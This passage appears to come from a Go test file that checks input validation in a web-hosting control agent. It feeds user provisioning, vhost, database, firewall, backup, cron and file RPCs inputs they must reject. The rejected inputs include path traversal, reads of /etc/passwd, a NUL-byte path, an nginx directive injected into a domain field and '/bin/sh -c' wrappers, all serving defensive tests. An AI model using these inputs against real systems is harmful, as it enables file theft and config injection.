		// ProvisionHostingUser: reserved usernames, format, UID/GID bounds, slice/quota limits
		{
			name: "provision reserved username root",
			call: func() error {
				_, err := srv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "root",
					Uid:           2001,
					Gid:           2001,
					PrimaryDomain: "alice.example.com",
					ShellAccess:   agentv1.HostingShellAccess_HOSTING_SHELL_ACCESS_DISABLED,
					SliceLimits:   validHostingSliceLimits(),
					QuotaLimits:   validHostingQuotaLimits(),
				})
				return err
			},
		},
		{
			name: "provision reserved username www-data",
			call: func() error {
				_, err := srv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "www-data",
					Uid:           2001,
					Gid:           2001,
					PrimaryDomain: "alice.example.com",
					ShellAccess:   agentv1.HostingShellAccess_HOSTING_SHELL_ACCESS_DISABLED,
					SliceLimits:   validHostingSliceLimits(),
					QuotaLimits:   validHostingQuotaLimits(),
				})
				return err
			},
		},
		{
			name: "provision reserved username whm",
			call: func() error {
				_, err := srv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "whm",
					Uid:           2001,
					Gid:           2001,
					PrimaryDomain: "alice.example.com",
					SliceLimits:   validHostingSliceLimits(),
					QuotaLimits:   validHostingQuotaLimits(),
				})
				return err
			},
		},
		{
			name: "provision reserved username cpanel",
			call: func() error {
				_, err := srv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "cpanel",
					Uid:           2001,
					Gid:           2001,
					PrimaryDomain: "alice.example.com",
					SliceLimits:   validHostingSliceLimits(),
					QuotaLimits:   validHostingQuotaLimits(),
				})
				return err
			},
		},
		{
			name: "provision reserved username hoist",
			call: func() error {
				_, err := srv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "hoist",
					Uid:           2001,
					Gid:           2001,
					PrimaryDomain: "alice.example.com",
					SliceLimits:   validHostingSliceLimits(),
					QuotaLimits:   validHostingQuotaLimits(),
				})
				return err
			},
		},
		{
			name: "provision UID below 2000",
			call: func() error {
				_, err := srv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "alice",
					Uid:           1999,
					Gid:           1999,
					PrimaryDomain: "alice.example.com",
					SliceLimits:   validHostingSliceLimits(),
					QuotaLimits:   validHostingQuotaLimits(),
				})
				return err
			},
		},
		{
			name: "provision UID above 60000",
			call: func() error {
				_, err := srv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "alice",
					Uid:           60001,
					Gid:           60001,
					PrimaryDomain: "alice.example.com",
					SliceLimits:   validHostingSliceLimits(),
					QuotaLimits:   validHostingQuotaLimits(),
				})
				return err
			},
		},
		{
			name: "provision GID mismatch",
			call: func() error {
				_, err := srv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "alice",
					Uid:           2001,
					Gid:           2002,
					PrimaryDomain: "alice.example.com",
					SliceLimits:   validHostingSliceLimits(),
					QuotaLimits:   validHostingQuotaLimits(),
				})
				return err
			},
		},
		{
			name: "provision slice memory_high exceeds memory_mb",
			call: func() error {
				limits := validHostingSliceLimits()
				limits.MemoryHighMb = 2048
				_, err := srv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "alice",
					Uid:           2001,
					Gid:           2001,
					PrimaryDomain: "alice.example.com",
					SliceLimits:   limits,
					QuotaLimits:   validHostingQuotaLimits(),
				})
				return err
			},
		},
		{
			name: "provision quota disk_quota_bytes zero",
			call: func() error {
				_, err := srv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "alice",
					Uid:           2001,
					Gid:           2001,
					PrimaryDomain: "alice.example.com",
					SliceLimits:   validHostingSliceLimits(),
					QuotaLimits:   &agentv1.HostingQuotaLimits{DiskQuotaBytes: 0, MaxInodes: 1000},
				})
				return err
			},
		},

		// UpdateHostingUserLimits
		{
			name: "update limits empty payload rejected",
			call: func() error {
				_, err := srv.UpdateHostingUserLimits(ctx, &agentv1.UpdateHostingUserLimitsRequest{
					AccountId: "acct_1",
					Username:  "alice",
					Uid:       2001,
				})
				return err
			},
		},
		{
			name: "update limits UID out of range",
			call: func() error {
				_, err := srv.UpdateHostingUserLimits(ctx, &agentv1.UpdateHostingUserLimitsRequest{
					AccountId:   "acct_1",
					Username:    "alice",
					Uid:         500,
					SliceLimits: validHostingSliceLimits(),
				})
				return err
			},
		},

		// SetHostingUserSuspended
		{
			name: "suspend missing template kind",
			call: func() error {
				_, err := srv.SetHostingUserSuspended(ctx, &agentv1.SetHostingUserSuspendedRequest{
					AccountId:    "acct_1",
					Username:     "alice",
					Uid:          2001,
					Suspended:    true,
					TemplateKind: agentv1.HostingSuspendTemplateKind_HOSTING_SUSPEND_TEMPLATE_KIND_UNSPECIFIED,
					Domains:      []string{"alice.example.com"},
				})
				return err
			},
		},
		{
			name: "suspend domain nginx directive injection",
			call: func() error {
				_, err := srv.SetHostingUserSuspended(ctx, &agentv1.SetHostingUserSuspendedRequest{
					AccountId:    "acct_1",
					Username:     "alice",
					Uid:          2001,
					Suspended:    true,
					TemplateKind: agentv1.HostingSuspendTemplateKind_HOSTING_SUSPEND_TEMPLATE_KIND_ACCOUNT_SUSPENDED_503,
					Domains:      []string{"alice.example.com;\nreturn 200;"},
				})
				return err
			},
		},

		// TerminateHostingUser
		{
			name: "terminate reserved username postgres",
			call: func() error {
				_, err := srv.TerminateHostingUser(ctx, &agentv1.TerminateHostingUserRequest{
					AccountId: "acct_1",
					Username:  "postgres",
					Uid:       2001,
				})
				return err
			},
		},

		// ApplyHostingDomainVhost: docroot_relpath traversal, absolute path, NUL, cross-user socket, shell argv
		{
			name: "vhost docroot_relpath parent traversal",
			call: func() error {
				_, err := srv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_PRIMARY,
					DocrootRelpath: "../bob/public_html",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_STATIC,
				})
				return err
			},
		},
		{
			name: "vhost docroot_relpath absolute path rejected",
			call: func() error {
				_, err := srv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_PRIMARY,
					DocrootRelpath: "/etc/passwd",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_STATIC,
				})
				return err
			},
		},
		{
			name: "vhost docroot_relpath null byte rejected",
			call: func() error {
				_, err := srv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_PRIMARY,
					DocrootRelpath: "public_html\x00/etc",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_STATIC,
				})
				return err
			},
		},
		{
			name: "vhost cross-user unix socket rejected",
			call: func() error {
				_, err := srv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_PRIMARY,
					DocrootRelpath: "public_html",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_PHP,
					RuntimeVersion: "8.3",
					SocketPath:     "/run/hoist-users/bob/php-8.3.sock",
				})
				return err
			},
		},
		{
			name: "vhost shell wrapper in entry_argv rejected",
			call: func() error {
				_, err := srv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "api.alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_SUBDOMAIN,
					DocrootRelpath: "apps/api",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_NODEJS,
					EntryArgv:      []string{"/bin/sh", "-c", "node index.js"},
					ListenPort:     10421,
				})
				return err
			},
		},
		{
			name: "vhost listen_port control-plane Valkey cache 16379 rejected",
			call: func() error {
				_, err := srv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "api.alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_SUBDOMAIN,
					DocrootRelpath: "apps/api",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_NODEJS,
					EntryArgv:      []string{"/usr/bin/node", "server.js"},
					ListenPort:     16379,
				})
				return err
			},
		},
		{
			name: "vhost listen_port control-plane Valkey queue 16380 rejected",
			call: func() error {
				_, err := srv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "api.alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_SUBDOMAIN,
					DocrootRelpath: "apps/api",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_NODEJS,
					EntryArgv:      []string{"/usr/bin/node", "server.js"},
					ListenPort:     16380,
				})
				return err
			},
		},
		{
			name: "vhost redirect target_url space injection rejected",
			call: func() error {
				_, err := srv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_PRIMARY,
					DocrootRelpath: "public_html",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_STATIC,
					Redirects: []*agentv1.HostingDomainRedirect{
						{SourcePath: "/old", TargetUrl: "https://example.com/a #comment", StatusCode: 301, Enabled: true},
					},
				})
				return err
			},
		},
		{
			name: "vhost redirect target_url tab rejected",
			call: func() error {
				_, err := srv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_PRIMARY,
					DocrootRelpath: "public_html",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_STATIC,
					Redirects: []*agentv1.HostingDomainRedirect{
						{SourcePath: "/old", TargetUrl: "/foo\tbar", StatusCode: 302, Enabled: true},
					},
				})
				return err
			},
		},
		{
			name: "vhost redirect target_url backslash rejected",
			call: func() error {
				_, err := srv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_PRIMARY,
					DocrootRelpath: "public_html",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_STATIC,
					Redirects: []*agentv1.HostingDomainRedirect{
						{SourcePath: "/old", TargetUrl: `/foo\bar`, StatusCode: 302, Enabled: true},
					},
				})
				return err
			},
		},

		// ProvisionUserDatabase: <username>_ prefix enforcement
		{
			name: "db name missing username prefix rejected",
			call: func() error {
				_, err := srv.ProvisionUserDatabase(ctx, &agentv1.ProvisionUserDatabaseRequest{
					AccountId:    "acct_1",
					Username:     "alice",
					Engine:       agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
					DatabaseName: "bob_wp",
					DbUsername:   "alice_wpuser",
					DbPassword:   "StrongPass1234!",
				})
				return err
			},
		},
		{
			name: "db name empty suffix after prefix rejected",
			call: func() error {
				_, err := srv.ProvisionUserDatabase(ctx, &agentv1.ProvisionUserDatabaseRequest{
					AccountId:    "acct_1",
					Username:     "alice",
					Engine:       agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
					DatabaseName: "alice_",
					DbUsername:   "alice_wpuser",
					DbPassword:   "StrongPass1234!",
				})
				return err
			},
		},
		{
			name: "db username missing username prefix rejected",
			call: func() error {
				_, err := srv.ProvisionUserDatabase(ctx, &agentv1.ProvisionUserDatabaseRequest{
					AccountId:    "acct_1",
					Username:     "alice",
					Engine:       agentv1.DatabaseEngine_DATABASE_ENGINE_MYSQL,
					DatabaseName: "alice_shop",
					DbUsername:   "root_shop",
					DbPassword:   "StrongPass1234!",
				})
				return err
			},
		},

		// ProvisionValkeyACL: cross-user prefix & control-plane port protection
		{
			name: "valkey acl cross-user key prefix rejected",
			call: func() error {
				_, err := srv.ProvisionValkeyACL(ctx, &agentv1.ProvisionValkeyACLRequest{
					AccountId: "acct_1",
					Username:  "alice",
					Password:  "ValkeySecretPassword123",
					KeyPrefix: "bob:",
					Enabled:   true,
					Port:      6379,
				})
				return err
			},
		},
		{
			name: "valkey acl control-plane cache port 16379 forbidden",
			call: func() error {
				_, err := srv.ProvisionValkeyACL(ctx, &agentv1.ProvisionValkeyACLRequest{
					AccountId: "acct_1",
					Username:  "alice",
					Password:  "ValkeySecretPassword123",
					KeyPrefix: "alice:",
					Enabled:   true,
					Port:      16379,
				})
				return err
			},
		},
		{
			name: "valkey acl control-plane queue port 16380 forbidden",
			call: func() error {
				_, err := srv.ProvisionValkeyACL(ctx, &agentv1.ProvisionValkeyACLRequest{
					AccountId: "acct_1",
					Username:  "alice",
					Password:  "ValkeySecretPassword123",
					KeyPrefix: "alice:",
					Enabled:   true,
					Port:      16380,
				})
				return err
			},
		},

		// SyncLoopbackFirewall
		{
			name: "loopback firewall uid_range_min below 2000 rejected",
			call: func() error {
				_, err := srv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					UidRangeMin: 1000,
					UidRangeMax: 60000,
				})
				return err
			},
		},
		{
			name: "loopback firewall port binding outside managed pool rejected",
			call: func() error {
				_, err := srv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					PortBindings: []*agentv1.LoopbackPortBinding{
						{Uid: 2001, Username: "alice", Port: 8080},
					},
				})
				return err
			},
		},
		{
			name: "loopback firewall cross-UID port collision rejected",
			call: func() error {
				_, err := srv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					PortBindings: []*agentv1.LoopbackPortBinding{
						{Uid: 2001, Username: "alice", Port: 10421},
						{Uid: 2002, Username: "bob", Port: 10421},
					},
				})
				return err
			},
		},
		{
			name: "loopback firewall allowed_shared_service_ports control-plane Valkey 16379 rejected",
			call: func() error {
				_, err := srv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					AllowedSharedServicePorts: []int32{5432, 16379},
				})
				return err
			},
		},
		{
			name: "loopback firewall allowed_shared_service_ports control-plane Valkey 16380 rejected",
			call: func() error {
				_, err := srv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					AllowedSharedServicePorts: []int32{5432, 16380},
				})
				return err
			},
		},
		{
			name: "loopback firewall port_binding control-plane Valkey 16379 rejected",
			call: func() error {
				_, err := srv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					PortBindings: []*agentv1.LoopbackPortBinding{
						{Uid: 2001, Username: "alice", Port: 16379},
					},
				})
				return err
			},
		},
		{
			name: "loopback firewall port_binding control-plane Valkey 16380 rejected",
			call: func() error {
				_, err := srv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					PortBindings: []*agentv1.LoopbackPortBinding{
						{Uid: 2001, Username: "alice", Port: 16380},
					},
				})
				return err
			},
		},
		{
			name: "loopback firewall blocked_control_plane_ports overlap with allowed_shared_service_ports rejected",
			call: func() error {
				_, err := srv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					BlockedControlPlanePorts:  []int32{8080, 16379, 16380},
					AllowedSharedServicePorts: []int32{5432, 8080},
				})
				return err
			},
		},
		{
			name: "loopback firewall blocked_control_plane_ports overlap with port_bindings rejected",
			call: func() error {
				_, err := srv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					BlockedControlPlanePorts: []int32{10500},
					PortBindings: []*agentv1.LoopbackPortBinding{
						{Uid: 2001, Username: "alice", Port: 10500},
					},
				})
				return err
			},
		},
		{
			name: "loopback firewall port_binding UID outside effective uidMin..uidMax rejected",
			call: func() error {
				_, err := srv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					UidRangeMin: 3000,
					UidRangeMax: 4000,
					PortBindings: []*agentv1.LoopbackPortBinding{
						{Uid: 2500, Username: "alice", Port: 10421},
					},
				})
				return err
			},
		},

		// MeasureHostingUsage
		{
			name: "measure usage without target rejected",
			call: func() error {
				_, err := srv.MeasureHostingUsage(ctx, &agentv1.MeasureHostingUsageRequest{})
				return err
			},
		},
		{
			name: "measure usage reserved username rejected",
			call: func() error {
				_, err := srv.MeasureHostingUsage(ctx, &agentv1.MeasureHostingUsageRequest{
					Username: "nobody",
				})
				return err
			},
		},

		// RunAccountBackup & RestoreAccountBackup
		{
			name: "run account backup destination inside /home rejected",
			call: func() error {
				_, err := srv.RunAccountBackup(ctx, &agentv1.RunAccountBackupRequest{
					AccountId:     "acct_1",
					BackupId:      "bkp_1",
					Username:      "alice",
					Uid:           2001,
					Kind:          agentv1.HostingBackupKind_HOSTING_BACKUP_KIND_FULL,
					LocalDestPath: "/home/alice/backup.tar.gz.enc",
					EncryptionKey: validBackupKey32(),
					AadMetadata:   &agentv1.HostingBackupAAD{AccountId: "acct_1", Username: "alice"},
				})
				return err
			},
		},
		{
			name: "run account backup mismatched AAD account rejected",
			call: func() error {
				_, err := srv.RunAccountBackup(ctx, &agentv1.RunAccountBackupRequest{
					AccountId:     "acct_1",
					BackupId:      "bkp_1",
					Username:      "alice",
					Uid:           2001,
					Kind:          agentv1.HostingBackupKind_HOSTING_BACKUP_KIND_FULL,
					LocalDestPath: "/var/lib/hosting-panel/account-backups/alice/bkp_1.tar.gz.enc",
					EncryptionKey: validBackupKey32(),
					AadMetadata:   &agentv1.HostingBackupAAD{AccountId: "acct_2", Username: "bob"},
				})
				return err
			},
		},
		{
			name: "run account backup cross-user database rejected",
			call: func() error {
				_, err := srv.RunAccountBackup(ctx, &agentv1.RunAccountBackupRequest{
					AccountId:     "acct_1",
					BackupId:      "bkp_1",
					Username:      "alice",
					Uid:           2001,
					Kind:          agentv1.HostingBackupKind_HOSTING_BACKUP_KIND_DATABASES,
					LocalDestPath: "/var/lib/hosting-panel/account-backups/alice/bkp_1.tar.gz.enc",
					EncryptionKey: validBackupKey32(),
					AadMetadata:   &agentv1.HostingBackupAAD{AccountId: "acct_1", Username: "alice"},
					Databases: []*agentv1.BackupDatabaseSpec{
						{
							Engine:       agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
							DatabaseName: "bob_secret",
							Username:     "bob_user",
						},
					},
				})
				return err
			},
		},
		{
			name: "restore account backup cross-user path rejected",
			call: func() error {
				_, err := srv.RestoreAccountBackup(ctx, &agentv1.RestoreAccountBackupRequest{
					AccountId:      "acct_1",
					BackupId:       "bkp_1",
					Username:       "alice",
					Uid:            2001,
					Gid:            2001,
					Kind:           agentv1.HostingBackupKind_HOSTING_BACKUP_KIND_FULL,
					StoragePath:    "/var/lib/hosting-panel/account-backups/bob/bkp_1.tar.gz.enc",
					EncryptionKey:  validBackupKey32(),
					AadMetadata:    &agentv1.HostingBackupAAD{AccountId: "acct_1", Username: "alice"},
					ExpectedSha256: validSHA256,
				})
				return err
			},
		},
		{
			name: "restore account backup missing expected_sha256 rejected",
			call: func() error {
				_, err := srv.RestoreAccountBackup(ctx, &agentv1.RestoreAccountBackupRequest{
					AccountId:     "acct_1",
					BackupId:      "bkp_1",
					Username:      "alice",
					Uid:           2001,
					Gid:           2001,
					Kind:          agentv1.HostingBackupKind_HOSTING_BACKUP_KIND_FULL,
					StoragePath:   "/var/lib/hosting-panel/account-backups/alice/bkp_1.tar.gz.enc",
					EncryptionKey: validBackupKey32(),
					AadMetadata:   &agentv1.HostingBackupAAD{AccountId: "acct_1", Username: "alice"},
				})
				return err
			},
		},

		// ProvisionUserDatabase drop_user & revoke_privileges invalid cases
		{
			name: "provision user db drop_user wrong prefix rejected",
			call: func() error {
				_, err := srv.ProvisionUserDatabase(ctx, &agentv1.ProvisionUserDatabaseRequest{
					AccountId:  "acct_1",
					Username:   "alice",
					Engine:     agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
					DbUsername: "bob_user",
					DropUser:   true,
				})
				return err
			},
		},
		{
			name: "provision user db revoke_privileges missing database_name rejected",
			call: func() error {
				_, err := srv.ProvisionUserDatabase(ctx, &agentv1.ProvisionUserDatabaseRequest{
					AccountId:        "acct_1",
					Username:         "alice",
					Engine:           agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
					DbUsername:       "alice_u",
					RevokePrivileges: true,
				})
				return err
			},
		},

		// ManageHostingFTPAccount
		{
			name: "manage ftp invalid login without @domain rejected",
			call: func() error {
				_, err := srv.ManageHostingFTPAccount(ctx, &agentv1.ManageHostingFTPAccountRequest{
					Username:     "alice",
					Uid:          2001,
					Gid:          2001,
					Login:        "deployonly",
					PasswordHash: "$2a$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy",
				})
				return err
			},
		},
		{
			name: "manage ftp traversal home_relpath rejected",
			call: func() error {
				_, err := srv.ManageHostingFTPAccount(ctx, &agentv1.ManageHostingFTPAccountRequest{
					Username:     "alice",
					Uid:          2001,
					Gid:          2001,
					Login:        "deploy@alice.example.com",
					HomeRelpath:  "../bob",
					PasswordHash: "$2a$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy",
				})
				return err
			},
		},
		{
			name: "manage ftp uid out of range rejected",
			call: func() error {
				_, err := srv.ManageHostingFTPAccount(ctx, &agentv1.ManageHostingFTPAccountRequest{
					Username:     "alice",
					Uid:          1000,
					Gid:          1000,
					Login:        "deploy@alice.example.com",
					PasswordHash: "$2a$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy",
				})
				return err
			},
		},

		// ManageHostingCronJob
		{
			name: "manage cron shell wrapper /bin/sh rejected",
			call: func() error {
				_, err := srv.ManageHostingCronJob(ctx, &agentv1.ManageHostingCronJobRequest{
					Username:    "alice",
					Uid:         2001,
					Gid:         2001,
					JobId:       "job_1",
					Name:        "bad",
					Schedule:    "0 * * * *",
					CommandArgv: []string{"/bin/sh", "-c", "id"},
					Enabled:     true,
				})
				return err
			},
		},
		{
			name: "manage cron env shell wrapper rejected",
			call: func() error {
				_, err := srv.ManageHostingCronJob(ctx, &agentv1.ManageHostingCronJobRequest{
					Username:    "alice",
					Uid:         2001,
					Gid:         2001,
					JobId:       "job_1",
					Name:        "badenv",
					Schedule:    "0 * * * *",
					CommandArgv: []string{"/usr/bin/env", "bash", "-c", "id"},
					Enabled:     true,
				})
				return err
			},
		},

		// ManageHostingFiles
		{
			name: "manage files parent traversal rejected",
			call: func() error {
				_, err := srv.ManageHostingFiles(ctx, &agentv1.ManageHostingFilesRequest{
					Op:       agentv1.HostingFileOp_HOSTING_FILE_OP_READ_FILE,
					Username: "alice",
					Uid:      2001,
					Gid:      2001,
					RelPath:  "../bob/secret.txt",
				})
				return err
			},
		},
		{
			name: "manage files absolute path rejected",
			call: func() error {
				_, err := srv.ManageHostingFiles(ctx, &agentv1.ManageHostingFilesRequest{
					Op:       agentv1.HostingFileOp_HOSTING_FILE_OP_READ_FILE,
					Username: "alice",
					Uid:      2001,
					Gid:      2001,
					RelPath:  "/etc/passwd",
				})
				return err
			},
		},
		{
			name: "manage files delete home root rejected",
			call: func() error {
				_, err := srv.ManageHostingFiles(ctx, &agentv1.ManageHostingFilesRequest{
					Op:       agentv1.HostingFileOp_HOSTING_FILE_OP_DELETE_ENTRY,
					Username: "alice",
					Uid:      2001,
					Gid:      2001,
					RelPath:  "",
				})
				return err
			},
		},

		// StreamAccountBackup
		{
			name: "stream backup cross-user path rejected",
			call: func() error {
				return srv.StreamAccountBackup(&agentv1.StreamAccountBackupRequest{
					Username:    "alice",
					StoragePath: "/var/lib/hosting-panel/account-backups/bob/bkp_1.tar.gz.enc",
				}, &fakeBackupStreamServer{ctx: ctx})
			},
		},
		{
			name: "stream backup path outside backup root rejected",
			call: func() error {
				return srv.StreamAccountBackup(&agentv1.StreamAccountBackupRequest{
					Username:    "alice",
					StoragePath: "/etc/passwd",
				}, &fakeBackupStreamServer{ctx: ctx})
			},
		},
	}

	for _, c := range invalidCases {
		t.Run(c.name, func(t *testing.T) {
			err := c.call()
			if err == nil {
				t.Fatalf("expected InvalidArgument error for %q, got nil", c.name)
			}
			if got := status.Code(err); got != codes.InvalidArgument {
				t.Fatalf("expected codes.InvalidArgument for %q, got %v (%v)", c.name, got, err)
			}
		})
	}
	if calls := hostingFake.calls.Load(); calls != 0 {
		t.Fatalf("expected 0 HostingOps backend invocations on invalid requests, got %d", calls)
	}

	// Valid requests for all 11 RPCs must return Unimplemented when deps.Hosting is nil,
	// and delegate cleanly when deps.Hosting is wired.
	nilDeps, _ := newFakeDeps()
	nilSrv := server.New(nilDeps)

	validCalls := []struct {
		name      string
		callNil   func() error
		callWired func() error
	}{
		{
			name: "ProvisionHostingUser",
			callNil: func() error {
				_, err := nilSrv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "alice",
					Uid:           2001,
					Gid:           2001,
					PrimaryDomain: "alice.example.com",
					ShellAccess:   agentv1.HostingShellAccess_HOSTING_SHELL_ACCESS_DISABLED,
					SliceLimits:   validHostingSliceLimits(),
					QuotaLimits:   validHostingQuotaLimits(),
					EnableCage:    true,
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.ProvisionHostingUser(ctx, &agentv1.ProvisionHostingUserRequest{
					AccountId:     "acct_1",
					Username:      "alice",
					Uid:           2001,
					Gid:           2001,
					PrimaryDomain: "alice.example.com",
					ShellAccess:   agentv1.HostingShellAccess_HOSTING_SHELL_ACCESS_DISABLED,
					SliceLimits:   validHostingSliceLimits(),
					QuotaLimits:   validHostingQuotaLimits(),
					EnableCage:    true,
				})
				if err != nil {
					return err
				}
				if resp.GetHomeDir() != "/home/alice" || resp.GetUserSliceUnit() != "hoist-user-alice.slice" {
					t.Fatalf("unexpected ProvisionHostingUser response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "UpdateHostingUserLimits",
			callNil: func() error {
				_, err := nilSrv.UpdateHostingUserLimits(ctx, &agentv1.UpdateHostingUserLimitsRequest{
					AccountId:   "acct_1",
					Username:    "alice",
					Uid:         2001,
					SliceLimits: validHostingSliceLimits(),
					QuotaLimits: validHostingQuotaLimits(),
					PhpVersions: []string{"8.3"},
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.UpdateHostingUserLimits(ctx, &agentv1.UpdateHostingUserLimitsRequest{
					AccountId:   "acct_1",
					Username:    "alice",
					Uid:         2001,
					SliceLimits: validHostingSliceLimits(),
					QuotaLimits: validHostingQuotaLimits(),
					PhpVersions: []string{"8.3"},
				})
				if err != nil {
					return err
				}
				if !resp.GetSliceUpdated() || !resp.GetQuotaUpdated() {
					t.Fatalf("unexpected UpdateHostingUserLimits response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "SetHostingUserSuspended",
			callNil: func() error {
				_, err := nilSrv.SetHostingUserSuspended(ctx, &agentv1.SetHostingUserSuspendedRequest{
					AccountId:    "acct_1",
					Username:     "alice",
					Uid:          2001,
					Suspended:    true,
					TemplateKind: agentv1.HostingSuspendTemplateKind_HOSTING_SUSPEND_TEMPLATE_KIND_BANDWIDTH_EXCEEDED_509,
					Domains:      []string{"alice.example.com"},
					Branding: &agentv1.HostingSuspendBranding{
						CompanyName: "Acme Host",
						SupportUrl:  "https://support.acme.example",
					},
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.SetHostingUserSuspended(ctx, &agentv1.SetHostingUserSuspendedRequest{
					AccountId:    "acct_1",
					Username:     "alice",
					Uid:          2001,
					Suspended:    true,
					TemplateKind: agentv1.HostingSuspendTemplateKind_HOSTING_SUSPEND_TEMPLATE_KIND_BANDWIDTH_EXCEEDED_509,
					Domains:      []string{"alice.example.com"},
				})
				if err != nil {
					return err
				}
				if !resp.GetSuspended() || resp.GetVhostsUpdated() != 1 {
					t.Fatalf("unexpected SetHostingUserSuspended response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "TerminateHostingUser",
			callNil: func() error {
